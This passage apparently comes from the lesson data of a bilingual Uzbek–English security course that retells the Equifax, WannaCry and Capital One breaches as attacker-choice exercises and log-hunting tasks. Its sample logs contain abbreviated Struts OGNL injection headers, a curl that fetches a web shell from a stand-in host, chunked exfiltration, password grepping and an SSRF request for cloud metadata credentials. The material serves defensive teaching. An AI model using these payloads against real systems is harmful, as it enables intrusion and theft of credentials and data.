                "Server fayllaridan shifrlanmagan ma’lumotlar bazasi login va parollarini topish",
                "Find unencrypted database usernames and passwords in the server’s files",
              ),
              t(
                "Tergovga ko‘ra, hujumchilar ochiq saqlangan hisob ma’lumotlarini topib, ular bilan portalga aloqasi yo‘q bazalarga ham kirgan.",
                "According to the investigation, the attackers found stored plain-text credentials and used them on databases unrelated to the portal.",
              ),
            ),
          ],
          hit: ["conf"],
          path: ["portal", "conf"],
          log: "grep -ri password /opt/app/conf  → db_user=… db_pass=…",
        },
        {
          tactic: TACTIC.lateral,
          situation: t(
            "Hisob ma’lumotlari qo‘lda. Tarmoq bo‘laklarga ajratilmagan (segmentatsiya yo‘q).",
            "The credentials are in hand. The network is not segmented.",
          ),
          moves: [
            ok(
              t(
                "Topilgan loginlar bilan boshqa bazalarga ulanib, minglab so‘rov yuborish",
                "Use the credentials on other databases and run thousands of queries",
              ),
              t(
                "Hujumchilar bir necha hafta ichida ~9 000 ta so‘rov yuborgan. Portal serveridan muhim bazalargacha yo‘l ochiq edi.",
                "Over several weeks the attackers ran about 9,000 queries. Nothing blocked the path from the portal server to the important databases.",
              ),
            ),
            no(
              t(
                "Barcha bazalarni bir zumda o‘chirib tashlash",
                "Delete every database at once",
              ),
              t(
                "Bu darhol sezilardi. Hujumchilar jim ishlab, ma’lumotni olishni xohlagan.",
                "That would be noticed at once. The attackers wanted the data, quietly.",
              ),
            ),
            no(
              t(
                "Har bir bazaga yangi parol qo‘yish",
                "Change every database password",
              ),
              t(
                "Bu xodimlarning ishini to‘xtatib, hujumni oshkor qiladi.",
                "That would break the staff’s work and expose the attack.",
              ),
            ),
          ],
          hit: ["dbs"],
          path: ["conf", "dbs"],
          log: 'for db in $DBS; do query "SELECT name, ssn, dob, addr …"; done   # ~9000 queries',
        },
        {
          tactic: TACTIC.exfil,
          situation: t(
            "Millionlab yozuv topildi. Endi ularni sezdirmay olib chiqish kerak.",
            "Millions of records found. Now they must leave without anyone noticing.",
          ),
          moves: [
            no(
              t(
                "Bitta 100 GB arxivni bir zumda yuklab olish",
                "Download one 100 GB archive in one go",
              ),
              t(
                "Bunday katta oqim tarmoq nazoratida darhol ko‘zga tashlanadi.",
                "A flow that size stands out at once.",
              ),
            ),
            no(
              t(
                "Ma’lumotni USB fleshkaga yozish",
                "Copy the data to a USB stick",
              ),
              t(
                "Hujumchi boshqa mamlakatda, masofada edi.",
                "The attacker was remote, in another country.",
              ),
            ),
            ok(
              t(
                "Ma’lumotni kichik bo‘laklarga bo‘lib, shifrlangan trafik ichida asta-sekin chiqarish",
                "Split the data into small pieces and send them out slowly inside encrypted traffic",
              ),
              t(
                "Trafik tekshiruvi qurilmasining sertifikati eskirgani uchun u shifrlangan oqimni ko‘rmadi. O‘g‘irlik 76 kun davom etdi.",
                "With its certificate expired, the inspection device was blind to encrypted traffic. The theft went on for 76 days.",
              ),
            ),
          ],
          hit: ["people"],
          path: ["dbs", "attacker"],
          log: "split dump.gz -b 10M | each part → https POST 192.0.2.88",
        },
      ],
      impact: t(
        "2017-yil 29-iyulda tekshiruv qurilmasining sertifikati yangilangach, shubhali trafik darhol ko‘rindi va hujum aniqlandi. ~147 million kishining shaxsiy ma’lumotlari o‘g‘irlangan edi. Equifax 700 million dollargacha bo‘lgan kelishuvga rozi bo‘ldi, rahbarlari iste’foga chiqdi. Ildiz sabab: tuzatish chiqqanidan 2 oy o‘tib ham yamalmagan bitta server, ochiq saqlangan parollar va bo‘linmagan tarmoq.",
        "On 29 July 2017, once the inspection device’s certificate was renewed, the suspicious traffic showed up at once. The personal data of about 147 million people had been stolen. Equifax agreed to a settlement of up to $700 million and its leaders resigned. Root causes: one server still unpatched two months after the fix, plain-text passwords and a flat network.",
      ),
    },
  },
  {
    id: 5,
    group: EQUIFAX,
    title: t("Equifax: veb-server jurnali", "Equifax: the web server log"),
    minutes: 8,
    intro: t(
      "Portalning kirish jurnali (access.log) — himoyachining eng yaxshi do‘sti. Unda oddiy foydalanuvchilarning fayl yuklashlari ham, hujumchining zaharli sarlavhalari ham yonma-yon turadi.",
      "The portal’s access log is a defender’s best friend. Ordinary users’ uploads and the attacker’s poisoned headers sit side by side in it.",
    ),
    analogy: t(
      "Pochta bo‘limida yuzlab posilka keladi. Ko‘pchiligining yorlig‘i oddiy, lekin bittasining yorlig‘ida “ochganingizda menga seyf kalitini bering” deb yozilgan.",
      "A post office gets hundreds of parcels. Most labels are normal, but one says “when you open me, hand me the safe key”.",
    ),
    theory: [
      t(
        "Oddiy fayl yuklashda Content-Type “multipart/form-data; boundary=…” ko‘rinishida bo‘ladi. Hujum so‘rovlarida u “%{” bilan boshlanadi — bu OGNL ifodasining belgisi.",
        "A normal upload has a Content-Type like “multipart/form-data; boundary=…”. In the attack requests it starts with “%{” — the mark of an OGNL expression.",
      ),
      t(
        "Hujumchi odatda tez orada zaiflikdan voz kechib, o‘z “web shell”ini — buyruq qabul qiladigan kichik sahifani — o‘rnatadi. Equifax serverlarida tergovchilar o‘nlab shunday web shell topgan.",
        "Attackers soon stop relying on the flaw and install a web shell — a small page that takes commands. Investigators found dozens of them on Equifax servers.",
      ),
      t(
        "Himoya: yamoqlarni muddatida o‘rnatish va qaysi tizimda qaysi kutubxona borligini bilish (SBOM), WAF qoidalari, sirlarni ochiq saqlamaslik, tarmoqni bo‘laklarga ajratish va tekshiruv qurilmalari sertifikatlarini kuzatish.",
        "Defence: patch on time and know which library runs where (an SBOM), WAF rules, no plain-text secrets, a segmented network and watching the certificates of inspection devices.",
      ),
    ],
    task: t(
      "Jurnaldan hujumchining barcha so‘rovlarini, jumladan uning web shell’iga murojaatini belgilang.",
      "Flag every attacker request in the log, including the visit to his web shell.",
    ),
    hint: t(
      "Bitta tashqi IP manzil bir necha marta “%{…}” sarlavhasini yuboradi, keyin o‘zi yuklagan sahifani ochadi. Ichki 10.x manzillar va oddiy multipart yuklash — normal.",
      "One outside address sends “%{…}” headers several times, then opens the page it uploaded. Internal 10.x addresses and the plain multipart upload are normal.",
    ),
    widget: {
      type: "loghunt",
      source: "acis-portal · access.log",
      lines: [
        '10.20.4.11 - - [13/May/2017:09:12:01] "GET /dispute/status.action?id=88213" 200 1532',
        '198.51.100.24 - - [13/May/2017:09:12:44] "GET /dispute/index.action" 200 8812',
        "203.0.113.9 - - [13/May/2017:09:13:05] \"POST /dispute/upload.action\" 200 37 ct=\"%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)…(#cmd='whoami')…}\"",
        '10.20.4.11 - - [13/May/2017:09:13:40] "POST /dispute/upload.action" 200 412 ct="multipart/form-data; boundary=----7d1a"',
        '203.0.113.9 - - [13/May/2017:09:14:12] "POST /dispute/upload.action" 200 2048 ct="%{…(#cmd=\'cat /opt/app/conf/db.properties\')…}"',
        '198.51.100.24 - - [13/May/2017:09:15:30] "GET /dispute/faq.action" 200 4410',
        '203.0.113.9 - - [13/May/2017:09:16:02] "POST /dispute/upload.action" 200 31 ct="%{…(#cmd=\'curl -o webapps/s.jsp http://192.0.2.88/s.jsp\')…}"',
        '203.0.113.9 - - [13/May/2017:09:16:40] "GET /dispute/s.jsp?c=ls+/" 200 640',
        '10.20.4.17 - - [13/May/2017:09:20:11] "GET /dispute/status.action?id=88214" 200 1529',
        '198.51.100.61 - - [13/May/2017:09:21:03] "POST /dispute/upload.action" 200 398 ct="multipart/form-data; boundary=----a9c2"',
      ],
      bad: [2, 4, 6, 7],
      why: t(
        "203.0.113.9 manzili Content-Type o‘rniga “%{…}” OGNL ifodasini yuborgan: avval whoami (kim bo‘lib ishlayapman?), keyin parollar fayli, so‘ng s.jsp web shell’ini yuklash. Oxirgi qatorda u zaiflikka ham muhtoj emas — shell orqali buyruq beradi. Oddiy multipart yuklashlar, hatto tashqi manzildan bo‘lsa ham, normal.",
        "203.0.113.9 sent “%{…}” OGNL expressions instead of a Content-Type: first whoami (who am I running as?), then the credentials file, then uploading the s.jsp web shell. In its last line it no longer needs the flaw — it gives commands through the shell. Plain multipart uploads are normal, even from outside addresses.",
      ),
    },
  },

  // --- WannaCry --------------------------------------------------------------
  {
    id: 6,
    group: WANNACRY,
    title: t(
      "WannaCry: bir kunda butun dunyo",
      "WannaCry: the whole world in a day",
    ),
    minutes: 9,
    intro: t(
      "2017-yil 12-may kuni bir necha soat ichida 150 dan ortiq mamlakatda kompyuter ekranlarida qizil oyna paydo bo‘ldi: “Fayllaringiz shifrlandi, 300 dollar bitkoin to‘lang”. Buyuk Britaniya kasalxonalari qabullarni bekor qildi.",
      "On 12 May 2017, within hours, a red window appeared on screens in over 150 countries: “Your files are encrypted, pay $300 in bitcoin”. British hospitals cancelled appointments.",
    ),
    analogy: t(
      "Gripp kabi: kasal odam xonadagi hammaga yuqtiradi, ular esa o‘z navbatida boshqa xonalarga. Emlangan (yamalgan) kompyuterlar esa kasallanmaydi.",
      "Like flu: a sick person infects everyone in the room, and they carry it to the next room. Vaccinated (patched) computers don’t catch it.",
    ),
    theory: [
      t(
        "EternalBlue — Windows’dagi SMBv1 fayl almashish protokoli zaifligidan (MS17-010) foydalanadigan eksploit. U AQSh NSA’si tomonidan yaratilgan deb hisoblanadi va 2017-yil aprelda Shadow Brokers guruhi uni ochiq e’lon qilgan. Microsoft tuzatishni bir oy oldin, 14-martda chiqargan edi.",
        "EternalBlue is an exploit for a flaw in Windows’ SMBv1 file-sharing protocol (MS17-010). It is believed to have been built by the US NSA and was published by the Shadow Brokers in April 2017. Microsoft had shipped the fix a month earlier, on 14 March.",
      ),
      t(
        "Qurt (worm) — odam yordamisiz o‘zi tarqaladigan dastur. WannaCry har bir yuqtirilgan kompyuterdan ichki tarmoq va internetdagi 445-portlarni skanerlab, keyingi qurbonni topgan.",
        "A worm spreads by itself, with no human help. From each infected computer WannaCry scanned port 445 on the internal network and the internet to find its next victim.",
      ),
      t(
        "Kill-switch: ishga tushishdan oldin dastur uzun, ma’nosiz domen nomiga ulanishga uringan. Domen javob bersa — to‘xtagan. Tadqiqotchi Markus Xatchins domenni ~10 dollarga ro‘yxatdan o‘tkazgach, yangi yuqtirishlar keskin kamaydi.",
        "Kill switch: before running, the program tried to reach a long, meaningless domain. If it answered, the program stopped. When researcher Marcus Hutchins registered the domain for about $10, new infections dropped sharply.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida WannaCry’ning yo‘lini bosib o‘ting: eksploitdan kasalxona tarmog‘idagi to‘lov oynasigacha.",
      "Play the attacker and follow WannaCry’s path: from the exploit to the ransom window on a hospital network.",
    ),
    hint: t(
      "WannaCry hech kimdan hech narsa so‘ramagan: na parol, na havolani bosish. U faqat ochiq 445-port va yamalmagan Windows’ni kutgan.",
      "WannaCry asked nobody for anything: no password, no click. It only needed an open port 445 and an unpatched Windows.",
    ),
    widget: {
      type: "chain",
      nodes: [
        {
          id: "attacker",
          label: t("Hujumchilar (Lazarus)", "Attackers (Lazarus)"),
          kind: "attacker",
          x: 9,
          y: 45,
        },
        {
          id: "pc1",
          label: t("445-porti ochiq kompyuter", "PC with port 445 open"),
          kind: "laptop",
          x: 32,
          y: 25,
        },
        {
          id: "kill",
          label: t("Kill-switch domeni", "Kill-switch domain"),
          kind: "dns",
          x: 32,
          y: 80,
        },
        {
          id: "pc2",
          label: t("Bo‘lim kompyuteri", "Ward computer"),
          kind: "laptop",
          x: 58,
          y: 25,
        },
        {
          id: "pc3",
          label: t("Registratura", "Reception desk"),
          kind: "laptop",
          x: 58,
          y: 72,
        },
        {
          id: "fs",
          label: t("Fayl serveri", "File server"),
          kind: "server",
          x: 84,
          y: 72,
        },
        {
          id: "mri",
          label: t("MRT apparati kompyuteri", "MRI scanner PC"),
          kind: "server",
          x: 84,
          y: 25,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.prep,
          situation: t(
            "2017-yil aprel. EternalBlue eksploiti internetda hamma uchun ochiq. Ko‘p tashkilotlar mart yamog‘ini hali o‘rnatmagan.",
            "April 2017. The EternalBlue exploit is free for anyone online. Many organisations haven’t installed the March patch.",
          ),
          moves: [
            no(
              t(
                "Har bir qurbonga alohida fishing xat yozish",
                "Write a phishing email to each victim",
              ),
              t(
                "Sekin. Tergov WannaCry fishing bilan tarqalganini topmagan — u ochiq SMB portlari orqali o‘zi tarqalgan.",
                "Too slow. Investigators found no phishing behind WannaCry — it spread on its own through open SMB ports.",
              ),
            ),
            ok(
              t(
                "EternalBlue’ni to‘lov dasturiga qo‘shib, o‘zi tarqaladigan qurt yasash",
                "Bolt EternalBlue onto ransomware to make a self-spreading worm",
              ),
              t(
                "Shu birikma WannaCry’ni bir kunda dunyo bo‘ylab tarqatdi: har bir qurbon keyingisini o‘zi qidirgan.",
                "That combination carried WannaCry around the world in a day: each victim went looking for the next.",
              ),
            ),
            no(
              t(
                "Microsoft serverini buzib, soxta yangilanish tarqatish",
                "Hack Microsoft and push a fake update",
              ),
              t(
                "Bunga hojat yo‘q edi: yamalmagan kompyuterlar juda ko‘p edi.",
                "No need: there were plenty of unpatched computers.",
              ),
            ),
          ],
          hit: [],
          log: "build wannacry.exe = ransomware + EternalBlue (MS17-010) + DoublePulsar",
        },
        {
          tactic: TACTIC.access,
          situation: t(
            "12-may. Qurt internetda tasodifiy manzillarning 445-portini (SMB) tekshiryapti.",
            "12 May. The worm probes port 445 (SMB) on random internet addresses.",
          ),
          moves: [
            no(
              t(
                "Foydalanuvchini havolani bosishga undash",
                "Get a user to click a link",
              ),
              t(
                "Qurt foydalanuvchini kutmagan — shuning uchun u kechasi ham tarqalgan.",
                "The worm never waited for users — that’s why it spread at night too.",
              ),
            ),
            no(
              t(
                "Windows paroliga lug‘at hujumi",
                "Run a dictionary attack on the Windows password",
              ),
              t(
                "Parol kerak emas: zaiflik autentifikatsiyadan oldin ishlaydi.",
                "No password needed: the flaw works before authentication.",
              ),
            ),
            ok(
              t(
                "445-porti ochiq, yamalmagan Windows’ga EternalBlue paketini yuborish",
                "Send the EternalBlue packets to an unpatched Windows with port 445 open",
              ),
              t(
                "Maxsus SMB paketlari kodni eng yuqori — SYSTEM huquqi bilan bajardi. Ichiga DoublePulsar orqa eshigi va to‘lov dasturi o‘rnatildi.",
                "Crafted SMB packets ran code with the highest — SYSTEM — rights. The DoublePulsar backdoor and the ransomware went in.",
              ),
            ),
          ],
          hit: ["pc1"],
          path: ["attacker", "pc1"],
          log: "smb 203.0.113.0/24:445 → EternalBlue → SYSTEM",
        },
        {
          tactic: TACTIC.exec,
          situation: t(
            "Dastur kompyuterga tushdi. Ishlashdan oldin u iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com domeniga ulanishga uriniyapti.",
            "The program has landed. Before running it tries to reach iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com.",
          ),
          moves: [
            ok(
              t(
                "Domen javob bermasa — davom etish, javob bersa — to‘xtash",
                "If the domain doesn’t answer, carry on; if it does, stop",
              ),
              t(
                "Bu kill-switch edi. Domen hali ro‘yxatdan o‘tmagan — dastur ishlashda davom etdi. Shu kuni kechroq Xatchins uni ro‘yxatdan o‘tkazdi va tarqalish sekinlashdi.",
                "This was the kill switch. The domain wasn’t registered yet, so the program carried on. Later that day Hutchins registered it and the spread slowed.",
              ),
            ),
            no(
              t(
                "Domen orqali hujumchilardan buyruq yuklab olish",
                "Download orders from the attackers through the domain",
              ),
              t(
                "WannaCry boshqaruvi Tor orqali bo‘lgan. Bu domen faqat “ishlash yoki to‘xtash” belgisi edi.",
                "WannaCry’s control ran over Tor. This domain was only a “run or stop” switch.",
              ),
            ),
            no(
              t(
                "Domenga o‘g‘irlangan fayllarni yuborish",
                "Upload stolen files to the domain",
              ),
              t(
                "WannaCry fayllarni o‘g‘irlamagan, faqat shifrlagan.",
                "WannaCry didn’t steal files, it encrypted them.",
              ),
            ),
          ],
          hit: [],
          path: ["pc1", "kill"],
          log: "GET http://iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com → no answer → continue",
        },
        {
          tactic: TACTIC.lateral,
          situation: t(
            "Kompyuter kasalxonaning ichki tarmog‘ida. Ichkarida firewall deyarli yo‘q.",
            "The computer sits on a hospital’s internal network. Inside there is hardly any firewall.",
          ),
          moves: [
            no(
              t("Faqat shu kompyuterda qolish", "Stay on this one computer"),
              t(
                "Qurtning kuchi — o‘zi tarqalishda.",
                "A worm’s power is spreading itself.",
              ),
            ),
            ok(
              t(
                "Ichki tarmoqdagi barcha manzillarning 445-portini skanerlab, EternalBlue bilan yuqtirish",
                "Scan port 445 on every internal address and infect with EternalBlue",
              ),
              t(
                "Ichki tarmoqda kompyuterlar bir-birining 445-portiga bemalol ulanardi. Bitta kompyuterdan butun bo‘lim zararlandi — eski Windows’li tibbiy uskunalar ham.",
                "Inside, computers could freely reach each other’s port 445. One machine infected a whole department — old Windows-based medical equipment too.",
              ),
            ),
            no(
              t("Wi-Fi parolini buzish", "Crack the Wi-Fi password"),
              t(
                "Kompyuter allaqachon ichki tarmoqda; Wi-Fi kerak emas.",
                "The computer is already inside; Wi-Fi is irrelevant.",
              ),
            ),
          ],
          hit: ["pc2", "pc3", "fs"],
          path: ["pc1", "pc2"],
          log: "scan 10.0.0.0/8:445 → 37 hosts → EternalBlue × 37",
        },
        {
          tactic: TACTIC.impact,
          situation: t(
            "Kasalxonaning o‘nlab kompyuterlari egallandi.",
            "Dozens of the hospital’s computers are taken.",
          ),
          moves: [
            no(
              t(
                "Ma’lumotlarni sotish uchun yuklab olish",
                "Download the data to sell",
              ),
              t("WannaCry ma’lumot o‘g‘irlamagan.", "WannaCry stole no data."),
            ),
            no(
              t(
                "Kompyuterlarni jimgina kuzatish",
                "Quietly watch the computers",
              ),
              t(
                "To‘lov dasturi jim turmaydi: u o‘zini darhol oshkor qilib, pul talab qiladi.",
                "Ransomware never stays quiet: it shows itself and demands money.",
              ),
            ),
            ok(
              t(
                "Fayllarni shifrlab, 300 dollarlik (3 kundan keyin 600) bitkoin to‘lovini talab qilish",
                "Encrypt the files and demand $300 in bitcoin ($600 after 3 days)",
              ),
              t(
                "Fayllar .WNCRY kengaytmasini oldi. 7 kun ichida to‘lanmasa, fayllar butunlay yo‘qolishi aytilgan.",
                "Files got the .WNCRY extension. The note warned they would be lost for good if not paid within 7 days.",
              ),
            ),
          ],
          hit: ["mri"],
          path: ["pc2", "mri"],
          log: "encrypt *.docx *.xlsx *.jpg *.dcm … → .WNCRY | ransom: $300 BTC",
        },
      ],
      impact: t(
        "Bir necha kunda 150 dan ortiq mamlakatda 200 mingdan ziyod kompyuter zararlandi. Buyuk Britaniya sog‘liqni saqlash tizimi (NHS) eng og‘ir jabrlanganlardan biri bo‘ldi: ~19 000 qabul va operatsiya bekor qilindi, ba’zi tez yordam mashinalari boshqa shifoxonalarga yo‘naltirildi. AQSh va Buyuk Britaniya hujumni Shimoliy Koreya bilan bog‘liq Lazarus guruhiga nisbat berdi. Tuzatish hujumdan 2 oy oldin chiqqan edi.",
        "Within days more than 200,000 computers in over 150 countries were hit. Britain’s NHS was among the worst affected: about 19,000 appointments and operations were cancelled and some ambulances were diverted. The US and UK attributed the attack to North Korea’s Lazarus group. The fix had been out for two months.",
      ),
    },
  },
  {
    id: 7,
    group: WANNACRY,
    title: t("WannaCry: voqealar tartibi", "WannaCry: the order of events"),
    minutes: 6,
    intro: t(
      "Tergovchi hujumni tushunish uchun birinchi navbatda vaqt chizig‘ini (timeline) tuzadi. WannaCry’ning vaqt chizig‘i bir narsani aniq ko‘rsatadi: himoyachilarda tayyorlanish uchun ikki oy bor edi.",
      "To understand an attack an investigator first builds a timeline. WannaCry’s timeline shows one thing clearly: defenders had two months to get ready.",
    ),
    analogy: t(
      "Yong‘in tekshiruvchisi kabi: “qachon gugurt yondi, qachon signal chaldi, qachon o‘t o‘chiruvchilar keldi” — tartib sababni ko‘rsatadi.",
      "Like a fire investigator: when the match was struck, when the alarm rang, when the firefighters came — the order reveals the cause.",
    ),
    theory: [
      t(
        "Yamoq (patch) chiqishi bilan uning nimani tuzatgani ochiq bo‘ladi. Hujumchilar tuzatishni tahlil qilib, zaiflikni o‘rganadi — shuning uchun yamoq chiqqandan keyin hujumlar odatda ko‘payadi.",
        "Once a patch is out, what it fixes becomes public. Attackers study the fix to learn the flaw — which is why attacks usually rise after a patch.",
      ),
      t(
        "WannaCry’dan 6 hafta o‘tib NotPetya xuddi shu EternalBlue bilan tarqaldi va kompaniyalarga milliardlab dollar zarar yetkazdi. Yamalmagan tizimlar bitta hujumdan keyin ham yamalmay qolgan edi.",
        "Six weeks after WannaCry, NotPetya spread with the same EternalBlue and caused billions of dollars of damage. Systems left unpatched after one attack were still unpatched.",
      ),
    ],
    task: t(
      "7 ta voqeani haqiqatda bo‘lgan tartibda joylashtiring. To‘g‘ri bo‘lgach, sanalar ko‘rinadi.",
      "Put the 7 events in the order they really happened. Once right, the dates appear.",
    ),
    hint: t(
      "Sabab oqibatdan oldin keladi: tuzatish → eksploit ochiq e’loni → tarqalish → kasalxonalar → kill-switch → keyingi hujum → aybdorni aniqlash.",
      "Causes come before effects: the fix → the exploit leak → the spread → the hospitals → the kill switch → the next attack → naming the culprit.",
    ),
    widget: {
      type: "timeline",
      events: [
        {
          when: t("2017-yil 14-mart", "14 Mar 2017"),
          what: t(
            "Microsoft MS17-010 yamog‘ini chiqardi — SMBv1 zaifligi tuzatildi.",
            "Microsoft releases MS17-010, fixing the SMBv1 flaw.",
          ),
        },
        {
          when: t("2017-yil 14-aprel", "14 Apr 2017"),
          what: t(
            "Shadow Brokers EternalBlue eksploitini internetga ochiq joylashtirdi.",
            "The Shadow Brokers publish the EternalBlue exploit online.",
          ),
        },
        {
          when: t("12-may, ertalab", "12 May, morning"),
          what: t(
            "WannaCry tarqala boshladi: Yevropa va Osiyoda birinchi yuqtirishlar.",
            "WannaCry starts spreading: first infections in Europe and Asia.",
          ),
        },
        {
          when: t("12-may, kun yarmi", "12 May, midday"),
          what: t(
            "NHS kasalxonalarida kompyuterlar to‘xtadi, qabullar bekor qilina boshladi.",
            "NHS hospital computers stop; appointments start being cancelled.",
          ),
        },
        {
          when: t("12-may, tushdan keyin", "12 May, afternoon"),
          what: t(
            "Markus Xatchins kill-switch domenini ro‘yxatdan o‘tkazdi — tarqalish sekinlashdi.",
            "Marcus Hutchins registers the kill-switch domain — the spread slows.",
          ),
        },
        {
          when: t("2017-yil 27-iyun", "27 Jun 2017"),
          what: t(
            "NotPetya xuddi shu EternalBlue bilan Ukrainadan dunyoga tarqaldi.",
            "NotPetya spreads from Ukraine across the world using the same EternalBlue.",
          ),
        },
        {
          when: t("2017-yil dekabr", "Dec 2017"),
          what: t(
            "AQSh va Buyuk Britaniya WannaCry’ni rasman Shimoliy Koreyaga nisbat berdi.",
            "The US and UK formally attribute WannaCry to North Korea.",
          ),
        },
      ],
    },
  },

  // --- Capital One -------------------------------------------------------------
  {
    id: 8,
    group: CAPITALONE,
    title: t(
      "Capital One: metadata kalitlari",
      "Capital One: the metadata keys",
    ),
    minutes: 10,
    intro: t(
      "2019-yilda Capital One bankining bulutdagi omborlaridan ~106 million mijozning kredit arizalari o‘g‘irlandi. Hujumchi birorta parolni ham buzmadi — u bankning o‘z serverini o‘ziga kalit olib berishga majbur qildi.",
      "In 2019 the credit applications of about 106 million Capital One customers were stolen from the bank’s cloud storage. The attacker cracked no password — she made the bank’s own server fetch the keys for her.",
    ),
    analogy: t(
      "Mehmonxona qabulxonasiga qo‘ng‘iroq qilib, “xodimlar xonasidagi qutidan kalitni olib, menga o‘qib bering” deyish — va xodim buni bajaradi.",
      "Phoning a hotel front desk and saying “grab the key from the staff room box and read it to me” — and the clerk does it.",
    ),
    theory: [
      t(
        "SSRF (Server-Side Request Forgery) — hujumchi serverni o‘z nomidan boshqa manzilga so‘rov yuborishga majbur qiladi. Server ichkaridan ko‘ra oladigan, tashqaridan esa yopiq manzillarga shu tarzda yetib boriladi.",
        "SSRF (Server-Side Request Forgery) makes a server send requests on the attacker’s behalf. That reaches addresses the server can see from inside but outsiders cannot.",
      ),
      t(
        "Bulutdagi har bir virtual serverda 169.254.169.254 manzilida metadata xizmati bor. U serverga biriktirilgan IAM rolining vaqtinchalik kalitlarini beradi. Eski IMDSv1’da buning uchun oddiy GET so‘rov yetarli edi.",
        "Every cloud virtual server has a metadata service at 169.254.169.254. It hands out temporary keys for the IAM role attached to the server. With the old IMDSv1 a plain GET request was enough.",
      ),
      t(
        "“Eng kam huquq” qoidasi: har bir rol faqat o‘ziga kerakli narsaga ruxsatga ega bo‘lishi kerak. Capital One’dagi WAF roli esa 700 dan ortiq S3 papka va omborni o‘qiy olardi.",
        "Least privilege: every role should be allowed only what it needs. Capital One’s WAF role, however, could read more than 700 S3 folders and buckets.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida noto‘g‘ri sozlangan WAF’dan S3 omborlarigacha yetib boring.",
      "As the attacker, get from a misconfigured WAF all the way to the S3 buckets.",
    ),
    hint: t(
      "Kalitlar bulut ichidagi maxsus manzilda yotadi. Uni o‘z kompyuteringizdan ocholmaysiz — lekin bankning serveri ocha oladi.",
      "The keys sit at a special address inside the cloud. You can’t open it from your laptop — but the bank’s server can.",
    ),
    widget: {
      type: "chain",
      nodes: [
        {
          id: "attacker",
          label: t("Hujumchi (Tor/VPN orqali)", "Attacker (via Tor/VPN)"),
          kind: "attacker",
          x: 9,
          y: 50,
        },
        {
          id: "waf",
          label: t("Noto‘g‘ri sozlangan WAF (EC2)", "Misconfigured WAF (EC2)"),
          kind: "server",
          x: 33,
          y: 50,
        },
        {
          id: "meta",
          label: t(
            "Metadata xizmati 169.254.169.254",
            "Metadata service 169.254.169.254",
          ),
          kind: "cloud",
          x: 56,
          y: 18,
        },
        {
          id: "role",
          label: t(
            "IAM roli: vaqtinchalik kalitlar",
            "IAM role: temporary keys",
          ),
          kind: "key",
          x: 56,
          y: 82,
        },
        {
          id: "s3",
          label: t("S3 omborlari (700+)", "S3 buckets (700+)"),
          kind: "database",
          x: 82,
          y: 30,
        },
        {
          id: "people",
          label: t("106 mln mijoz arizasi", "106 million applications"),
          kind: "users",
          x: 82,
          y: 78,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.recon,
          situation: t(
            "2019-yil mart. Hujumchi — ilgari bulut provayderida ishlagan muhandis — internetda noto‘g‘ri sozlangan veb-ilova xavfsizlik devorlarini (WAF) qidiryapti.",
            "March 2019. The attacker — a former engineer at a cloud provider — searches the internet for misconfigured web application firewalls (WAFs).",
          ),
          moves: [
            no(
              t(
                "Bank xodimlariga fishing xat yuborish",
                "Send phishing emails to bank staff",
              ),
              t(
                "Kerak bo‘lmadi: xato sozlama tashqaridan ko‘rinib turardi.",
                "Not needed: the misconfiguration was visible from outside.",
              ),
            ),
            ok(
              t(
                "WAF orqali boshqa manzillarga so‘rov yuborib ko‘rish: u so‘rovni uzatib yuboradimi?",
                "Send requests for other addresses through the WAF: does it pass them on?",
              ),
              t(
                "Capital One’ning WAF’i tashqi so‘rovni server nomidan boshqa manzilga uzatardi. Bu SSRF — server hujumchining qo‘liga aylandi.",
                "Capital One’s WAF forwarded outside requests to other addresses on the server’s behalf. That’s SSRF — the server became the attacker’s hand.",
              ),
            ),
            no(
              t("Bankomatlarni buzish", "Break into ATMs"),
              t(
                "Ma’lumotlar bulutda, bankomatlarda emas.",
                "The data was in the cloud, not in ATMs.",
              ),
            ),
          ],
          hit: ["waf"],
          path: ["attacker", "waf"],
          log: "curl 'https://waf.target/?url=http://example.org' → 200 (forwarded!)",
        },
        {
          tactic: TACTIC.creds,
          situation: t(
            "WAF so‘rovlarni uzatadi. Bulutdagi har bir server ichidan 169.254.169.254 metadata xizmati ko‘rinadi.",
            "The WAF forwards requests. Every cloud server can see the metadata service at 169.254.169.254 from inside.",
          ),
          moves: [
            no(
              t(
                "169.254.169.254 ni o‘z kompyuteridan ochish",
                "Open 169.254.169.254 from her own computer",
              ),
              t(
                "Bu manzil faqat bulut ichidagi serverdan ishlaydi — shuning uchun SSRF kerak edi.",
                "That address only works from inside the cloud — which is why SSRF was needed.",
              ),
            ),
            ok(
              t(
                "WAF orqali …/latest/meta-data/iam/security-credentials/ manziliga so‘rov yuborish",
                "Ask through the WAF for …/latest/meta-data/iam/security-credentials/",
              ),
              t(
                "Metadata xizmati WAF rolining vaqtinchalik kalitlarini (AccessKeyId, SecretAccessKey, Token) qaytardi. IMDSv1 hech qanday qo‘shimcha tekshiruv talab qilmagan.",
                "The metadata service returned the WAF role’s temporary keys (AccessKeyId, SecretAccessKey, Token). IMDSv1 asked for nothing more.",
              ),
            ),
            no(
              t(
                "Bank saytining login sahifasiga SQL injeksiya",
                "SQL-inject the bank’s login page",
              ),
              t(
                "Bu boshqa zaiflik. Kalitlar metadata xizmatida edi.",
                "A different flaw. The keys were in the metadata service.",
              ),
            ),
          ],
          hit: ["meta"],
          path: ["waf", "meta"],
          log: "GET ?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ISRM-WAF-Role → {AccessKeyId: ASIA…}",
        },
        {
          tactic: TACTIC.privesc,
          situation: t(
            "Qo‘lda WAF rolining kalitlari. Bu rol nimalarga ruxsat berishini bilish kerak.",
            "She holds the WAF role’s keys. Time to learn what the role is allowed to do.",
          ),
          moves: [
            ok(
              t(
                "Kalitlarni o‘z kompyuterida sozlab, bulut API orqali S3 omborlari ro‘yxatini so‘rash",
                "Load the keys on her own machine and list the S3 buckets through the cloud API",
              ),
              t(
                "Rol WAF uchun keragidan ancha ko‘p huquqqa ega edi: 700 dan ortiq papka va omborni ko‘rish va o‘qish. “Eng kam huquq” qoidasi buzilgan edi.",
                "The role had far more rights than a WAF needs: it could list and read over 700 folders and buckets. Least privilege had been broken.",
              ),
            ),
            no(
